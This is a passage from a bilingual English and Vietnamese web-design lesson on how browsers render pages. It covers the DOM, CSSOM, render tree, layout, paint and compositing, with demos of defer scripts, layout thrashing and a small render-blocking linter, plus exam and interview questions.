<pre><code class="language-html">&lt;script defer src="02b-script-defer.js"&gt;&lt;/script&gt;</code></pre>
<p>Result: <em>4 p elements seen</em>, <code>readyState</code> is <code>interactive</code> (parsing is done), <code>#cuoi</code> is found. The takeaway to write in your notes: a plain script runs while the DOM is only half built; <code>defer</code> runs when the DOM is complete.</p>

<p><strong>Step 3 — <code>left</code> or <code>transform</code>?</strong> Open <code>03-animation.html</code>: the red dot moves with <code>left</code> (layout), the blue dot with <code>transform</code> (composite). Open DevTools → <strong>Rendering</strong> → turn on <strong>Paint flashing</strong>, then go to Performance, record 3 seconds and compare the Rendering/Painting parts. Then click the button <em>"Block the main thread for 2 seconds"</em> (a busy loop of 2 seconds on the main thread):</p>
<pre><code class="language-javascript">var t0 = performance.now();
while (performance.now() - t0 &lt; 2000) { /* busy, nothing else can run */ }</code></pre>
<p>On Chrome/Edge you will usually see the red dot <strong>freeze</strong> for the 2 seconds while the blue dot keeps sliding — because the <code>transform</code> animation is handled by the compositor and does not need the main thread. Note: if your operating system has "reduce motion" turned on, both dots stand still (the sample page deliberately respects that setting); turn it off to run the experiment. On Firefox/Safari the result may differ; the goal is to observe, not to check right or wrong.</p>

<p><strong>Step 4 — Measure layout thrashing for real.</strong> Open <code>04-thrash.html</code>, click <em>XEN KẼ</em> (interleaved) and <em>GOM</em> (batched) in turn; each time the page prints the milliseconds for 2000 elements:</p>
<pre><code class="language-javascript">// INTERLEAVED: write then read at once =&gt; layout on every pass
for (var i = 0; i &lt; N; i++) {
  var w = items[i].offsetWidth;
  items[i].style.width = (w + 20) + 'px';
}
// BATCHED: read everything, then write everything
for (var i = 0; i &lt; N; i++) ws.push(items[i].offsetWidth);
for (var j = 0; j &lt; N; j++) items[j].style.width = (ws[j] + 20) + 'px';</code></pre>
<p>The numbers depend on the machine, but the direction never changes: when this lesson was checked on one machine, the interleaved style took over 2 seconds while the batched style took a few milliseconds (your machine will give different numbers). Record Performance while clicking the interleaved button and look at the Main track: a dense band of <code>Layout</code> blocks (possibly with a forced-reflow warning); with the batched button there is a single block.</p>

<p><strong>Step 5 — Run a small "linter" that finds render blockers.</strong> <code>06-trang-xau.html</code> ("bad page") and <code>06-trang-tot.html</code> ("good page") are two versions of the same page. Run <code>node 06-audit.mjs</code> (Node can do this because it only reads HTML text and needs no DOM):</p>
<pre><code class="language-javascript">for (const m of html.matchAll(/&lt;script([^&gt;]*)&gt;/gi)) {
  // no src =&gt; inline; has src but no defer/async/module =&gt; BLOCKS the parser
}</code></pre>
<div class="out">== 06-trang-xau.html
  CSS 06-style.css: CHAN render
  CSS 06-in.css: media="print" -&gt; khong chan man hinh
  script 06-app.js: CHAN parser
  script noi tuyen: chay ngay luc parse
  script 06-cuoi.js: CHAN parser
  @import trong &lt;style&gt;: tai noi tiep, nen doi sang &lt;link&gt;
  img 06-banner.svg: THIEU width/height -&gt; de gay xe dich bo cuc
  img 06-avatar.svg: co width/height
== 06-trang-tot.html
  CSS 06-style.css: CHAN render
  CSS 06-in.css: media="print" -&gt; khong chan man hinh
  script 06-app.js: defer: khong chan
  script 06-cuoi.js: defer: khong chan
  img 06-banner.svg: co width/height
  img 06-avatar.svg: co width/height</div>
<p>The bad page is caught for: a parser-blocking script, <code>@import</code>, an image missing <code>width/height</code>; the good page fixes them all. Remember this is a regex reading text, only for practising the mindset; the real checking is done by Lighthouse and Performance.</p>

<h3>🎯 What the exam asks</h3>
<p>This topic rarely appears verbatim in the TE (which leans on syntax, units and the box model), but the ideas below arrive as questions about <code>display/visibility</code>, <code>defer</code> and <code>transition</code>, and they help you explain things in the PE and in interviews. The questions below were written for this lesson in scenario style, imitating the real format.</p>
<ol>
<li><strong>Question 1.</strong> A dot must slide sideways as smoothly as possible; which property should you animate? A) <code>left</code> B) <code>margin-left</code> C) <code>transform: translateX()</code> D) <code>width</code>.<br><strong>Answer: C.</strong> Only transform (and opacity) can be handled at the composite step; A, B and D all pull in layout. The most tempting option is A because it "also moves the dot".</li>
<li><strong>Question 2.</strong> <code>&lt;head&gt;&lt;script src="app.js"&gt;&lt;/script&gt;&lt;/head&gt;</code>, and app.js takes 3 seconds to download. What happens? A) The page shows normally, the script runs in the background B) The page body is not built/shown until the script has downloaded and run C) Only images are slow D) The browser ignores the script.<br><strong>Answer: B.</strong> A plain script blocks the parser. Fix: <code>defer</code>. A is wrong because that is the behaviour of <code>async/defer</code>, not the default.</li>
<li><strong>Question 3.</strong> Which element still takes space in the layout but cannot be clicked? A) <code>display: none</code> B) <code>visibility: hidden</code> C) <code>opacity: 0</code> D) <code>position: static</code>.<br><strong>Answer: B.</strong> C can still be clicked (the trap), A takes no space, D is just the default positioning.</li>
<li><strong>Question 4.</strong> Which change can trigger a reflow (layout)? A) <code>color</code> B) <code>background-color</code> C) <code>width</code> D) <code>opacity</code>.<br><strong>Answer: C.</strong> A and B only paint; D only composites.</li>
<li><strong>Question 5.</strong> What is the render tree built from? A) Only the HTML text B) The DOM combined with the CSSOM, dropping <code>display: none</code> elements C) Only the CSSOM D) The DOM, including <code>display: none</code> elements.<br><strong>Answer: B.</strong> D is the trap: <code>display: none</code> is in the DOM but not in the render tree.</li>
</ol>
<p><strong>PE-style task:</strong> "The <em>Sign up</em> button grows slightly on hover, and the surrounding elements must not move". A solution in the right direction:</p>
<pre><code class="language-css">.btn { transition: transform .2s; }
.btn:hover { transform: scale(1.05); }  /* no width/height change, so no reflow */</code></pre>
<p>Common ways to lose marks: using <code>width/padding</code> inside <code>:hover</code> so neighbouring buttons jump; forgetting <code>transition</code> so the button "snaps" to the new size; sprinkling <code>will-change</code> everywhere. Elimination tip for multiple choice: on seeing "smooth / no jank" think transform/opacity; on seeing "blocking / blank page" think plain script or render-blocking CSS. Review the whole exam map in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d6-1-on-te">lesson T.1</a>.</p>

<h3>How teams work in production</h3>
<ul>
<li><strong>Review conventions:</strong> many teams write down "animations use only transform/opacity"; code review will catch <code>top/left/width/height</code> inside <code>transition/@keyframes</code>.</li>
<li><strong>Scripts:</strong> default to <code>defer</code> or <code>type="module"</code>; third-party scripts (analytics, chat) use <code>async</code> or are loaded late. In Next.js (the React framework cuongthai.com uses), the <code>next/script</code> component has a <code>strategy</code> prop (<code>beforeInteractive</code>, <code>afterInteractive</code>, <code>lazyOnload</code>) to choose when to load. See also the <a href="/courses/nextjs">Next.js course</a>.</li>
<li><strong>Images:</strong> always declare sizes so the browser reserves space before the image loads (<code>next/image</code> asks you for sizes for the same reason). See <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">lesson 4.3</a>.</li>
<li><strong>Very long lists:</strong> do not dump thousands of rows into the DOM; use pagination or "list virtualisation" (build only the rows currently visible, for example the react-window library).</li>
<li><strong>Measure before optimising:</strong> record Performance or run Lighthouse, fix the most expensive spot, then measure again. When using React, remember it only reduces the number of DOM edits; every edit still goes through the browser's pipeline (see the <a href="/courses/react">React course</a> and <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">lesson A.5</a>).</li>
<li><strong>To go deeper on measuring:</strong> <a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">web-foundations lesson 14.4 — Measuring performance</a>.</li>
</ul>
<div class="note-ct">On a site like cuongthai.com: when adding effects to a menu or a post card, the rules above are the first thing to check; and a lesson cover image needs declared dimensions so the text below it does not jump.</div>

<h3>What interviewers ask</h3>
<ol>
<li><strong>"From the moment the browser receives HTML until text appears, what happens?"</strong> Short answer: parse HTML into the DOM, parse CSS into the CSSOM, combine into the render tree, layout computes positions/sizes, paint produces pixels, composite stacks layers. CSS blocks rendering, a plain script blocks the parser.</li>
<li><strong>"How does reflow differ from repaint? Which is more expensive?"</strong> Reflow (layout) recomputes geometry; repaint redraws pixels when geometry is unchanged. Reflow is more expensive and triggers a repaint. Example: changing <code>width</code> is a reflow; changing <code>background-color</code> is only a repaint.</li>
<li><strong>"Why is animating transform better than left?"</strong> Transform/opacity only need compositing of an already-painted layer, skipping layout and paint, and can run on the compositor thread while the main thread is busy; left forces layout every frame. Adding one sentence about <code>will-change</code> and the memory cost of layers will impress.</li>
<li><strong>Bonus:</strong> "How does <code>defer</code> differ from <code>async</code>?" — defer runs in order after parsing finishes; async runs as soon as it has downloaded, with no order guarantee.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Open your running project (or <code>06-trang-xau.html</code> if you have none yet). Copy <code>06-audit.mjs</code> next to your page, change the list of files at the bottom to your page's name, and run it with Node.</li>
<li>Turn every "CHAN parser" line into <code>defer</code> (move inline scripts into files if needed), remove <code>@import</code>, add <code>width/height</code> to images. Run the linter again.</li>
<li>Find an effect in your page that animates <code>left/top/width/margin</code>; rewrite it with <code>transform</code>. Turn on Paint flashing and compare before/after.</li>
<li>Record 3 seconds of Performance while the effect runs; take a screenshot of the Main track (or copy the names of the blocks you see) into your project notes.</li>
</ol><p><strong>Done when:</strong> the linter shows no "CHAN parser" line for scripts in <code>&lt;head&gt;</code> and no "THIEU width/height"; your effect only uses <code>transform</code>/<code>opacity</code>; and you can say in one sentence why each change is faster.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">DOM (Document Object Model)</span><span class="v">The tree of nodes in RAM that the parser builds from HTML.</span></div>
<div class="kv"><span class="k">CSSOM (CSS Object Model)</span><span class="v">The parsed structure of CSS rules, used to compute each element's style.</span></div>
<div class="kv"><span class="k">Render tree</span><span class="v">The DOM with styles, containing only nodes that produce a drawn box.</span></div>
<div class="kv"><span class="k">Layout / Reflow</span><span class="v">The step that computes the position and size of every box; redone when geometry changes.</span></div>
<div class="kv"><span class="k">Paint / Repaint</span><span class="v">The step that produces pixels for boxes; redone when only appearance changes.</span></div>
<div class="kv"><span class="k">Composite</span><span class="v">Stacking the painted layers in order and showing them on screen, usually via the GPU.</span></div>
<div class="kv"><span class="k">Main thread</span><span class="v">The thread that runs JS, parsing, style and layout; when it is busy the page freezes.</span></div>
<div class="kv"><span class="k">Jank</span><span class="v">A frame that arrives later than its budget (for example 16.67 ms at 60 Hz).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>The pipeline: HTML → DOM, CSS → CSSOM, render tree, layout, paint, composite.</li>
<li>CSS blocks rendering; a plain script blocks the parser — use <code>defer</code> for your scripts and <code>media</code> for CSS not needed immediately.</li>
<li><code>display: none</code> is dropped from the render tree; <code>visibility: hidden</code> and <code>opacity: 0</code> still take space; only <code>opacity: 0</code> still receives clicks.</li>
<li>Changing geometry properties causes reflow (most expensive); changing colour/shadow causes repaint; changing transform/opacity usually needs only compositing.</li>
<li>Reading a size right after writing styles forces a synchronous layout; batch reads first, writes after.</li>
<li>Measure with DevTools Performance and Rendering before optimising; hiding with CSS is not security.</li>
</ul>

<a class="link-card" href="https://web.dev/articles/critical-rendering-path" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">web.dev — Critical rendering path</span><span class="lc-sub">Google's article explaining the path from bytes to pixels, with diagrams.</span></span>
</a>
<a class="link-card" href="https://web.dev/articles/rendering-performance" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">web.dev — Rendering performance</span><span class="lc-sub">Frame budget, layout thrashing, and why transform/opacity are preferred.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/CSS/will-change" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">MDN — will-change</span><span class="lc-sub">When to use it and when not to, with notes on memory cost.</span></span>
</a>
<h3>📚 Full course material</h3>
<ul>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-15-1-rendering-pipeline">web-foundations lesson 15.1 — From HTML to pixels</a>: walks the whole rendering pipeline again with more examples of what blocks each step.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-14-4-performance">web-foundations lesson 14.4 — Measuring performance</a>: how to read the DevTools numbers and Lighthouse reports.</li>
<li><a href="/courses/web-foundations/learn?lessonSlug=wf-12-2-transition-animation">web-foundations lesson 12.2 — Transition and animation</a>: the syntax and practice behind the transform/opacity advice.</li>
</ul>
</div>
<div class="ml-vi">
<span class="eyebrow">WED201c · Nâng cao · Bài A.2 · Trình duyệt vẽ trang</span>
<h2>Trình duyệt vẽ trang bằng một dây chuyền 6 bước — hiểu nó, bạn sẽ biết vì sao trang bị giật và sửa được</h2>
<p class="lead">Bạn gõ HTML, CSS, JavaScript; còn <strong>trình duyệt (browser)</strong> mới là người biến chúng thành điểm ảnh trên màn hình. Bài này mở "hộp đen" đó: HTML → DOM, CSS → CSSOM, render tree, layout, paint, composite. Học xong bạn giải thích được vì sao một script đặt sai chỗ làm trang trắng, vì sao đổi <code>left</code> thì giật còn đổi <code>transform</code> thì mượt, và đọc được biểu đồ DevTools Performance ở mức nhập môn.</p>

<h3>Bài này nằm ở đâu trong môn (và vì sao đáng học)</h3>
<p>Phần nền ("trình duyệt đọc HTML rồi dựng trang") ứng với <strong>MOOC 1 – Module 1 "How it works", buổi 1</strong>, bạn đã gặp ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">bài 1.5</a>. Chuyện transition/transform thuộc <strong>MOOC 2 – Module 4, buổi 5</strong> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">bài 2.9</a>). Còn reflow/repaint, composite, thứ tự tải script/CSS và DevTools Performance là phần <strong>vượt giáo trình</strong>: giáo trình dạy bạn VIẾT trang, bài này dạy bạn vì sao trang viết đúng mà vẫn chậm.</p>
<p>Ba tình huống thật sẽ gặp:</p>
<ul>
<li><strong>Đồ án SWP391</strong>: menu trượt ra từ cạnh trái bị giật trên điện thoại cũ của một bạn trong nhóm. Nguyên nhân thường nằm ở thuộc tính được animate, không phải ở "điện thoại yếu".</li>
<li><strong>OJT ở công ty</strong>: reviewer ghi vào pull request "đừng animate <code>top/left/width</code>, dùng <code>transform</code>". Bạn cần hiểu để không chỉ làm theo.</li>
<li><strong>Trang thật như cuongthai.com</strong>: ảnh không khai báo kích thước làm chữ nhảy xuống khi ảnh tải xong; script đặt ở <code>&lt;head&gt;</code> làm trang trắng lâu hơn cần thiết.</li>
</ul>
<div class="callout ok">Bài này <strong>không</strong> nhắc lại cách vẽ cây DOM (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-6-dom-ngu-nghia">bài 1.6</a>), box model (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-7-box-model">bài 2.7</a>) hay cú pháp <code>defer/async</code> (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d3-5-js-nen-tang">bài 3.5</a>). Nó nối các mảnh đó thành MỘT bức tranh chạy theo thời gian. Muốn học sâu hơn về cơ chế bên trong: khoá Courses, <a href="/courses/web-foundations/learn?lessonSlug=wf-15-1-rendering-pipeline">web-foundations bài 15.1 — Từ HTML tới điểm ảnh</a>.</div>

<h3>Bức tranh lớn: dây chuyền 6 bước từ chữ HTML tới điểm ảnh</h3>
<p>Liên tưởng đời thường: bạn thuê thợ làm nội thất. <strong>Bản vẽ</strong> là HTML (có những gì, nằm trong cái gì). <strong>Bảng vật liệu và màu sơn</strong> là CSS. Thợ gộp hai thứ thành <strong>danh sách hạng mục thật sự cần làm</strong> (cái tủ nào bị gạch bỏ thì khỏi làm). Rồi <strong>đo đạc</strong> từng món (kích thước, vị trí). Rồi <strong>sơn</strong>. Cuối cùng <strong>xếp các tấm kính trong suốt chồng lên nhau</strong> — mỗi tấm vẽ một phần — để ra bức tranh hoàn chỉnh. Muốn dịch chuyển một chiếc tủ, chỉ cần trượt cả tấm kính chứa nó, khỏi sơn lại. Hãy nhớ hình ảnh "tấm kính" này: nó chính là lý do <code>transform</code> mượt.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">HTML → DOM</span><span class="lz-d">Parse (phân tích cú pháp) chữ HTML thành cây nút DOM trong RAM.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">CSS → CSSOM</span><span class="lz-d">Parse CSS thành cây quy tắc kiểu dáng CSSOM; tính ra kiểu cuối cùng cho từng phần tử.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Render tree</span><span class="lz-d">Ghép DOM với kiểu, chỉ giữ phần tử sẽ được vẽ (cây hiển thị).</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Layout</span><span class="lz-d">Dàn trang: tính vị trí và kích thước (px) của từng chiếc hộp.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Paint</span><span class="lz-d">Tô: tạo điểm ảnh cho chữ, nền, viền, bóng, ảnh của từng lớp.</span></div>
<div class="lz-step"><span class="lz-k">Bước 6</span><span class="lz-t">Composite</span><span class="lz-d">Ghép các lớp theo đúng thứ tự chồng và đưa lên màn hình.</span></div>
</div>
<p>Hai chữ <strong>reflow</strong> và <strong>repaint</strong> bạn sẽ gặp khắp nơi: <em>reflow</em> = làm lại bước 4 (layout) và hệ quả của nó; <em>repaint</em> = làm lại bước 5 (paint). Trong DevTools của Chrome, bước 4 hiện tên là <strong>Layout</strong>; nhiều tài liệu gọi nó là reflow. Hai tên, một việc.</p>
<div class="callout warn">Đây là <strong>mô hình khái niệm</strong>. Trình duyệt thật chia nhỏ hơn (tính style riêng, pre-paint, raster, tạo lớp…) và tên bước khác nhau giữa Chrome, Firefox, Safari. Nhưng thứ tự lớn "DOM + CSSOM → layout → paint → composite" đúng cho mọi trình duyệt, và nó đủ để giải thích mọi hiện tượng trong bài.</div>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Composite</span><span class="lz-v">Rẻ nhất: chỉ ghép lại các lớp đã vẽ sẵn (thường do GPU — bộ xử lý đồ hoạ — làm).</span></div>
<div class="lz-layer"><span class="lz-k">Paint</span><span class="lz-v">Vừa: vẽ lại điểm ảnh của một vùng; vẫn phải ghép lớp sau đó.</span></div>
<div class="lz-layer"><span class="lz-k">Layout</span><span class="lz-v">Đắt nhất: tính lại hình học của cả nhóm hộp, rồi vẽ lại, rồi ghép lại.</span></div>
</div>
<p>Quy tắc vàng của cả bài nằm ở hình trên: <strong>thuộc tính bạn đổi quyết định dây chuyền chạy lại từ tầng nào — và tầng càng cao (layout) thì càng tốn công.</strong></p>

<h3>Bước 1–2: HTML thành DOM, CSS thành CSSOM</h3>
<p>Ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-5-web-chay-the-nao">bài 1.5</a> bạn biết: byte → ký tự → thẻ (token) → nút → cây DOM. Hai điều mới đáng nhớ:</p>
<ul>
<li><strong>HTML được parse theo dòng chảy (streaming)</strong>: byte về tới đâu, trình duyệt dựng DOM tới đó, không đợi tải xong cả tệp. Vì thế một trang dài có thể hiện dần từ trên xuống.</li>
<li><strong>CSS thì khác: CSSOM (CSS Object Model — mô hình đối tượng CSS) phải đầy đủ mới dùng được.</strong> Lý do: quy tắc viết sau có thể ĐÈ quy tắc viết trước (cascade, xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-6-selector-specificity">bài 2.6</a>). Nếu vẽ khi mới đọc nửa tệp CSS, người dùng sẽ thấy trang "nhảy" sang kiểu khác khi nửa sau về. Nên trình duyệt đợi — đó là gốc của khái niệm <em>render-blocking CSS</em> ở phần sau.</li>
</ul>
<p>Sau khi có DOM và CSSOM, trình duyệt <strong>tính style cuối cùng (computed style)</strong> cho mỗi phần tử: giải cascade, kế thừa, đổi <code>em/rem</code> ra px; còn <code>%</code> và <code>vw</code> phải đợi tới layout mới chốt, vì lúc đó mới biết kích thước hộp. Tab <em>Computed</em> trong DevTools bạn dùng ở bài 2.6–2.7 hiển thị chính kết quả này.</p>
<p>Để "thấy" bước 1, đây là bộ parse đồ chơi (chỉ khoảng 25 dòng; trình duyệt thật phức tạp hơn nhiều nhưng ý tưởng y hệt): nó đọc từng thẻ, dùng một <em>ngăn xếp (stack)</em> nhớ "đang ở trong thẻ nào", và in cây:</p>
<pre><code class="language-javascript">// Cốt lõi của parser đồ chơi (đủ file: 01-toy-dom.mjs)
const stack = [root];
for (const tok of html.match(re)) {
  const top = stack[stack.length - 1];
  if (tok.startsWith('&lt;/')) {
    stack.pop();                         // thẻ đóng: quay về cha
  } else if (tok.startsWith('&lt;')) {
    const node = { name, children: [] }; // thẻ mở: tạo nút con
    top.children.push(node);
    if (!VOID.has(name)) stack.push(node);
  } else {
    top.children.push({ name: '#text', text: tok.trim() });
  }
}</code></pre>
<p>Chạy với một trang nhỏ có <code>&lt;head&gt;</code> và <code>&lt;body&gt;</code> (thụt lề = quan hệ cha–con):</p>
<div class="out">#document
  html
    head
      meta
      title
        "CLB Code"
    body
      h1
        "Xin chao"
      p.note
        "Hoc"
        strong
          "web"
        "vui"
      p.secret
        "An di"
Tong so nut trong cay DOM: 15</div>
<p>Để ý <code>#text</code>: mỗi đoạn chữ cũng là một nút DOM. Và <code>strong</code> nằm TRONG <code>p.note</code>, nên <code>strong</code> là cháu của body còn chữ "web" là chắt (nằm sâu 3 tầng dưới body) — đúng như bạn vẽ cây ở bài 1.6.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "View Source" và tab Elements không giống nhau.</strong> View Source (Ctrl+U) cho bạn chữ HTML server gửi về. Tab Elements của DevTools cho bạn <em>DOM hiện tại</em>, đã qua sửa lỗi của parser và đã bị JavaScript chỉnh. Khi trang trông khác tệp bạn viết, hãy nhìn Elements, đừng nhìn tệp. Câu hỏi "trình duyệt dựa vào gì để vẽ" có đáp án là DOM + CSSOM, không phải "chữ HTML".</p></div>

<h3>Bước 3: render tree — chỉ giữ những gì sẽ được vẽ</h3>
<p><strong>Render tree (cây hiển thị)</strong> = DOM + kiểu, <em>bỏ những nút không tạo ra hộp</em>. Ví dụ không vào render tree: <code>&lt;head&gt;</code>, <code>&lt;meta&gt;</code>, <code>&lt;title&gt;</code>, <code>&lt;script&gt;</code> (stylesheet có sẵn của trình duyệt đặt chúng <code>display: none</code>) và mọi phần tử bạn đặt <code>display: none</code> — kể cả toàn bộ con cháu của nó. Ngược lại, <strong>hộp tạo bởi <code>::before</code>/<code>::after</code> có trong render tree dù không có trong DOM</strong> (xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">bài 2.9</a>).</p>
<p>Mô hình nhỏ dưới đây dựng render tree từ một DOM có 4 đoạn <code>&lt;p&gt;</code>: 3 đoạn ẩn theo ba kiểu và 1 đoạn bình thường để đối chiếu (đủ file: <code>02-render-tree.mjs</code>):</p>
<pre><code class="language-javascript">function build(n, depth = 0) {
  const s = styleOf(n);               // style tính từ "CSSOM"
  if (s.display === 'none') {         // display:none =&gt; bỏ cả cây con
    dropped.push(name);
    return;
  }
  kept.push(name);                    // còn lại: vào render tree
  n.children.forEach((c) =&gt; build(c, depth + 1));
}</code></pre>
<div class="out">RENDER TREE:
html
  body
    h1.tieude
    p.tang-hinh  (chiem cho, khong ve)
    p.trong-suot  (chiem cho, ve trong suot)
    p.thuong
Bi bo (display:none): head, p.an-hoan-toan
So nut: DOM = 10, render tree = 6</div>
<p>Ba kiểu "ẩn" cho ba kết quả rất khác. Bảng này đáng thuộc, vì vừa là bẫy đề thi vừa là lỗi thật hằng ngày:</p>
<table>
<thead><tr><th>Cách ẩn</th><th>Có trong render tree?</th><th>Còn chiếm chỗ?</th><th>Còn nhận click?</th><th>Trình đọc màn hình</th></tr></thead>
<tbody>
<tr><td><code>display: none</code></td><td>Không</td><td>Không (layout coi như không tồn tại)</td><td>Không</td><td>Bỏ qua</td></tr>
<tr><td><code>visibility: hidden</code></td><td>Có</td><td>Có (chỗ trống vẫn còn)</td><td>Không</td><td>Bỏ qua</td></tr>
<tr><td><code>opacity: 0</code></td><td>Có</td><td>Có</td><td><strong>CÓ</strong></td><td>Vẫn đọc</td></tr>
</tbody>
</table>
<p>Hệ quả quan trọng: đổi <code>display</code> làm layout chạy lại (hộp xuất hiện/biến mất, đẩy các hộp khác), còn đổi <code>opacity</code> thì không đụng layout. Đó là lý do hiệu ứng "mờ dần" rẻ hơn "co lại tới biến mất". Trợ năng (screen reader — trình đọc màn hình) xem <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">bài 1.8</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng <code>opacity: 0</code> là "ẩn hẳn".</strong> Hộp vẫn nằm đó, vẫn bắt click, vẫn được trình đọc màn hình đọc, người dùng bàn phím vẫn Tab vào được nếu nó là link/nút. Muốn ẩn thật cho mọi người dùng thì dùng <code>display: none</code> (hoặc thuộc tính <code>hidden</code>). Phần "Góc kẻ xấu" bên dưới cho thấy hậu quả khi hiểu nhầm điều này.</p></div>

<h3>Bước 4: layout (reflow) — đo từng chiếc hộp</h3>
<p><strong>Layout (dàn trang)</strong> trả lời câu hỏi: "mỗi hộp rộng bao nhiêu px, cao bao nhiêu px, nằm ở toạ độ nào?" Nó dùng: kích thước khung nhìn (viewport), box model (<a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-7-box-model">bài 2.7</a>), <code>display</code>, <code>position</code>, flex/grid, cỡ chữ và nội dung thật (đoạn văn dài hơn thì cao hơn). Các đơn vị tương đối như <code>%</code>, <code>vw</code>, <code>em</code> chỉ "chốt" ra px ở bước này.</p>
<p>Layout chạy lần đầu khi trang mở; chạy lại (<strong>reflow</strong>) mỗi khi hình học có thể đã đổi:</p>
<ul>
<li>đổi <code>width, height, margin, padding, border, font-size, display, position, top/left</code>…;</li>
<li>thêm / xoá / đổi chữ của phần tử trong DOM;</li>
<li>đổi kích thước cửa sổ, xoay màn hình điện thoại, hiện thanh cuộn;</li>
<li>ảnh tải xong mà <code>&lt;img&gt;</code> không có sẵn <code>width/height</code> (hộp đổi từ 0 sang kích thước thật), hoặc web font tải xong làm chữ rộng khác đi;</li>
<li><strong>đọc</strong> một số thuộc tính hình học ngay sau khi vừa ghi — "layout thrashing", có phần riêng bên dưới.</li>
</ul>
<p>Vì sao layout đắt? Hình học các hộp <em>phụ thuộc lẫn nhau</em>. Đoạn văn trên dài thêm một dòng thì mọi thứ phía dưới tụt xuống; hộp cha rộng ra thì con theo. Trình duyệt phải tính lại cả nhánh bị ảnh hưởng, đôi khi cả trang. Trình duyệt có tối ưu (chỉ tính lại vùng "dơ"), nhưng bạn không nên trông chờ vào đó.</p>
<div class="callout ok"><strong>Mẹo nhớ nhanh:</strong> hỏi "thay đổi này có làm hộp NÀY hoặc hộp KHÁC đổi kích thước / vị trí không?" Có ⇒ layout. Không, nhưng nhìn khác đi (màu, bóng) ⇒ chỉ paint. Chỉ dời / phóng / làm mờ <em>nguyên cả hộp đã vẽ</em> ⇒ chỉ composite.</div>

<h3>Bước 5–6: paint (repaint) và composite — sơn rồi ghép lớp</h3>
<p><strong>Paint (vẽ điểm ảnh)</strong>: trình duyệt đi qua các hộp theo thứ tự chồng (nền → viền → nội dung…, liên quan stacking context ở <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d2-9-vi-tri-hieu-ung">bài 2.9</a>) và tạo ra điểm ảnh. Trang thường được chia thành nhiều <strong>lớp (layer)</strong> — như các tấm kính ở phần liên tưởng. Phần tử có animation <code>transform/opacity</code> đang chạy, <code>will-change: transform</code>, video… thường được tách thành lớp riêng.</p>
<p><strong>Composite (ghép lớp)</strong>: các lớp đã vẽ sẵn được xếp chồng đúng thứ tự, áp <code>transform</code> và <code>opacity</code> của từng lớp, rồi đưa lên màn hình. Việc này làm trên một luồng riêng (compositor thread), thường dựa vào GPU, <strong>không cần chờ luồng chính (main thread)</strong> — luồng đang chạy JavaScript, parse, style, layout của bạn.</p>
<p>Bảng dưới (quy tắc thường gặp trên Chromium — đúng cho trường hợp phổ biến, chi tiết có thể khác đôi chút giữa các trình duyệt) cho biết đổi thuộc tính nào thì dây chuyền chạy lại từ bước nào:</p>
<pre><code class="language-javascript">const STAGES = ['Layout', 'Paint', 'Composite'];
const TRIGGER = {
  'width': 'Layout', 'left': 'Layout', 'margin': 'Layout',
  'background-color': 'Paint', 'box-shadow': 'Paint',
  'transform': 'Composite', 'opacity': 'Composite',
};
// đổi thuộc tính thì chạy lại từ bước đó TỚI HẾT
const stagesFor = (p) =&gt; STAGES.slice(STAGES.indexOf(TRIGGER[p]));</code></pre>
<div class="out">thuoc tinh        chay lai cac buoc
width             Layout -&gt; Paint -&gt; Composite
height            Layout -&gt; Paint -&gt; Composite
margin            Layout -&gt; Paint -&gt; Composite
padding           Layout -&gt; Paint -&gt; Composite
top               Layout -&gt; Paint -&gt; Composite
left              Layout -&gt; Paint -&gt; Composite
font-size         Layout -&gt; Paint -&gt; Composite
display           Layout -&gt; Paint -&gt; Composite
color             Paint -&gt; Composite
background-color  Paint -&gt; Composite
box-shadow        Paint -&gt; Composite
border-radius     Paint -&gt; Composite
visibility        Paint -&gt; Composite
outline           Paint -&gt; Composite
transform         Composite
opacity           Composite
Chi can Composite (re nhat): transform, opacity</div>
<p>Đọc kết quả: <code>left</code> và <code>width</code> kéo theo ba bước; <code>background-color</code> còn hai; <code>transform</code>, <code>opacity</code> chỉ còn một. Đây là câu trả lời cho "vì sao animate transform/opacity" — chi tiết ở phần riêng bên dưới.</p>
